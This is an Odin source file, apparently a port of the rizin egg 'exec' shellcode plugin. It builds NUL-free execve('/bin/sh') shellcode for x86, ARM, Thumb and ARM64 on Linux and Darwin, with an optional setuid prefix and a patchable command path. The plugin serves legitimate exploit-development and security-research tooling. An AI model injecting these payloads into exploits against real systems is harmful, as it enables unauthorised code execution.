// SPDX-FileCopyrightText: 2011 pancake <pancake@nopcode.org>
// SPDX-License-Identifier: LGPL-3.0-only

package rz_egg

import "core:c/libc"
import util "rz:util/odin"

// Machine code that executes a shell.

@(private = "file")
SHELL :: "\x2f\x62\x69\x6e\x2f\x73\x68"

// SHELL follows these two.
@(private = "file")
X86_DARWIN_PREFIX :: "\x41\xb0\x02\x49\xc1\xe0\x18\x49\x83\xc8\x17"
@(private = "file")
X86_DARWIN_EXECUTE ::
	"\xeb\x12\x5f\x49\x83\xc0\x24\x4c\x89\xc0\x48\x31\xd2\x52" + "\x57\x48\x89\xe6\x0f\x05\xe8\xe9\xff\xff\xff"
@(private = "file")
X86_DARWIN_SETUID :: "\x31\xff\x4c\x89\xc0\x0f\x05"

@(private = "file")
X86_32_LINUX ::
	"\x31\xc0\x50\x68" +
	"\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e" + // /bin//sh, in two parts
	"\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80"

// Contains the negated path as a 64-bit number, which has no NUL then.
@(private = "file")
X86_64_LINUX ::
	"\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"
@(private = "file")
X86_64_LINUX_PATH_OFFSET :: 4

@(private = "file")
ARM_LINUX ::
	"\x02\x20\x42\xe0\x1c\x30\x8f\xe2\x04\x30\x8d\xe5" +
	"\x08\x20\x8d\xe5\x13\x02\xa0\xe1\x07\x20\xc3\xe5\x04\x30\x8f\xe2" +
	"\x04\x10\x8d\xe2\x01\x20\xc3\xe5\x0b\x0b\x90\xef" +
	SHELL

@(private = "file")
THUMB_LINUX ::
	"\x01\x30\x8f\xe2\x13\xff\x2f\xe1\x78\x46\x0c\x30\xc0\x46\x01\x90" +
	"\x49\x1a\x92\x1a\x0b\x27\x01\xdf" +
	SHELL

// execve("/bin/sh", NULL, NULL) up to the number of the system call.
@(private = "file")
ARM64_EXECVE_ARGUMENTS ::
	"\xe0\x45\x8c\xd2" + // mov x0, 0x622f
	"\x20\xcd\xad\xf2" + // movk x0, 0x6e69, lsl 16
	"\xe0\x65\xce\xf2" + // movk x0, 0x732f, lsl 32
	"\x00\x0d\xe0\xf2" + // movk x0, 0x68, lsl 48
	"\xff\x43\x00\xd1" + // sub sp, sp, 0x10
	"\xe0\x03\x00\xf9" + // str x0, [sp]
	"\xe0\x03\x00\x91" + // mov x0, sp
	"\x01\x00\x80\xd2" + // mov x1, 0
	"\x02\x00\x80\xd2" // mov x2, 0

@(private = "file")
ARM64_LINUX ::
	ARM64_EXECVE_ARGUMENTS +
	"\xa8\x1b\x80\xd2" + // mov x8, 221
	"\x01\x00\x00\xd4" // svc 0

@(private = "file")
ARM64_DARWIN ::
	ARM64_EXECVE_ARGUMENTS +
	"\x70\x07\x80\xd2" + // mov x16, 59
	"\x01\x10\x00\xd4" // svc 0x80

@(private = "file")
report_bits :: proc "contextless" (egg: ^Egg) {
	libc.fprintf(libc.stderr, "Unsupported arch %d bits\n", egg.bits)
}

// path_offset is the place of the path in the code, or 0 if it can't be changed.
@(private = "file")
darwin_code :: proc "contextless" (egg: ^Egg, is_setuid: bool) -> (code: string, path_offset: int) {
	switch egg.arch {
	case ARCH_X86:
		if is_setuid {
			CODE :: X86_DARWIN_PREFIX + X86_DARWIN_SETUID + X86_DARWIN_EXECUTE
			return CODE + SHELL, len(CODE)
		}
		CODE :: X86_DARWIN_PREFIX + X86_DARWIN_EXECUTE
		return CODE + SHELL, len(CODE)
	case ARCH_ARM:
		if egg.bits == 64 {
			return ARM64_DARWIN, 0
		}
		util.rz_log(#procedure, #file, #line, .Error, nil, "Unsupported arch %d bits\n", egg.bits)
	}
	return "", 0
}

@(private = "file")
linux_code :: proc "contextless" (egg: ^Egg) -> string {
	switch egg.arch {
	case ARCH_X86:
		switch egg.bits {
		case 32:
			return X86_32_LINUX
		case 64:
			return X86_64_LINUX
		}
		report_bits(egg)
	case ARCH_ARM:
		switch egg.bits {
		case 16:
			return THUMB_LINUX
		case 32:
			return ARM_LINUX
		case 64:
			return ARM64_LINUX
		}
		report_bits(egg)
	}
	return ""
}

@(private = "file")
build :: proc "c" (egg: ^Egg) -> ^util.Buffer {
	shell := rz_egg_option_get(egg, "cmd")
	defer util.free(rawptr(shell))
	setuid := rz_egg_option_get(egg, "suid")
	defer util.free(rawptr(setuid))
	// "false" and an option which is not set have the same meaning.
	is_setuid := setuid != nil && ([^]u8)(setuid)[0] != 'f'

	code: string
	path_offset: int
	// Set if the path is a part of an instruction.
	immediate: u64
	path := ([^]u8)(shell)[:util.strlen(shell) if shell != nil else 0]
	switch egg.os {
	case OS_OSX, OS_DARWIN, OS_IOS, OS_MACOS:
		code, path_offset = darwin_code(egg, is_setuid)
	case OS_LINUX:
		if is_setuid {
			libc.fprintf(libc.stderr, "no suid for this platform\n")
		}
		code = linux_code(egg)
		if egg.arch == ARCH_X86 && egg.bits == 64 && len(path) > 0 {
			if len(path) < size_of(immediate) {
				#reverse for character in path {
					immediate = immediate << 8 | u64(character)
				}
				immediate = -immediate
			} else {
				libc.fprintf(libc.stderr, "Unsupported CMD length\n")
			}
			path = nil
		}
	case:
		libc.fprintf(libc.stderr, "Unsupported os %x\n", egg.os)
	}
	if len(code) == 0 {
		return nil
	}

	buffer := util.rz_buf_new_with_bytes(raw_data(code), u64(len(code)))
	if buffer == nil {
		return nil
	}
	if immediate != 0 {
		bytes := transmute([8]u8)u64le(immediate)
		// The bytes are copied.
		util.rz_buf_write_at(buffer, X86_64_LINUX_PATH_OFFSET, ([^]u8)(rawptr(&bytes)), size_of(bytes))
	}
	if len(path) > 0 {
		if path_offset != 0 {
			// With the NUL.
			util.rz_buf_write_at(buffer, u64(path_offset), raw_data(path), u64(len(path) + 1))
		} else {
			libc.fprintf(libc.stderr, "Cannot set shell\n")
		}
	}
	return buffer
}

@(export)
rz_egg_plugin_exec: Plugin = {
	name  = "exec",
	type  = PLUGIN_SHELLCODE,
	desc  = "execute cmd=/bin/sh suid=false",
	build = build,
}
